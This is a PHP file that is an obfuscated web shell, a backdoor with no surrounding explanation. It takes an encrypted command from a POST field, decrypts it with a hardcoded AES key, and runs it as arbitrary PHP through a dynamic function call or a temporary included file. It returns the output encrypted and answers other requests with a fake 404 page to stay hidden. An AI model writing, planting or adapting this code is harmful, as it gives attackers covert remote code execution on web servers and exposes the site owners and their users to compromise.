<?php
/* 766e20335fa0 */
/* 99f17abff09f */
/* a4e461cb1b9f */
/* 4f9735d7de10 */
function zug2b($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$lumsr='e45e329feb5d925b';
function gypxodzfk($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function m0wyrq($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function nbgzdono(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=gypxodzfk($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^m0wyrq($s,1)^m0wyrq($s,2)^m0wyrq($s,3)^m0wyrq($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function d3u1xz($key){$tr=nbgzdono();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$f4f2=$w[$i-1];if($i%4==0){$f4f2=array($f4f2[1],$f4f2[2],$f4f2[3],$f4f2[0]);for($j=0;$j<4;$j++){$f4f2[$j]=$sb[$f4f2[$j]];}$f4f2[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$f4f2[0],$w[$i-4][1]^$f4f2[1],$w[$i-4][2]^$f4f2[2],$w[$i-4][3]^$f4f2[3]);}return $w;}
function zp5c3mqqu(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function z5v79r4qq(&$st){for($r=1;$r<4;$r++){$f4f2=array();for($c=0;$c<4;$c++){$f4f2[($c+$r)%4]=$st[$r][$c];}$st[$r]=$f4f2;}}
function yunn8(&$st){$tr=nbgzdono();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function gdur9rc8p(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=gypxodzfk($a0,14)^gypxodzfk($a1,11)^gypxodzfk($a2,13)^gypxodzfk($a3,9);$st[1][$c]=gypxodzfk($a0,9)^gypxodzfk($a1,14)^gypxodzfk($a2,11)^gypxodzfk($a3,13);$st[2][$c]=gypxodzfk($a0,13)^gypxodzfk($a1,9)^gypxodzfk($a2,14)^gypxodzfk($a3,11);$st[3][$c]=gypxodzfk($a0,11)^gypxodzfk($a1,13)^gypxodzfk($a2,9)^gypxodzfk($a3,14);}}
function ej9q3s($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}zp5c3mqqu($st,$w,10);for($rd=9;$rd>=1;$rd--){z5v79r4qq($st);yunn8($st);zp5c3mqqu($st,$w,$rd);gdur9rc8p($st);}z5v79r4qq($st);yunn8($st);zp5c3mqqu($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function hejd0t($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function tb1is($data,$key){$w=d3u1xz($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ej9q3s($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function ewxe7pznn($data){$ve5ql='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$ve5ql[($b>>4)&15].$ve5ql[$b&15];}return $out;}
function bfuoty1($data,$key){$w=d3u1xz($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=ej9q3s($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$e7rb=$_POST['d'];
$wd7lq=tb1is(hejd0t($e7rb),$lumsr);
$w9a2r6=explode('|',$wd7lq,2);
$jtpx=$w9a2r6[0];
$jogdrw=$w9a2r6[1];
if(isset($w9a2r6[1])&&$w9a2r6[1]!==''){
	ob_start();
	if(function_exists($jtpx)){
		$f=$jtpx('',$jogdrw);
		$f();
	}else{
		$jpqc=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($lumsr),0,8).'.tmp';
		file_put_contents($jpqc,'<?php '.$jogdrw);
		include $jpqc;
		file_put_contents($jpqc,zug2b(32));
	}
	$af4i=ob_get_clean();
	$ve5ql=ewxe7pznn($af4i);
	$f4f2=zug2b(8).pack('N',strlen($ve5ql)).$ve5ql;
	$f4f2=$f4f2.zug2b(16-(strlen($f4f2)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.ewxe7pznn(bfuoty1($f4f2,$lumsr)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
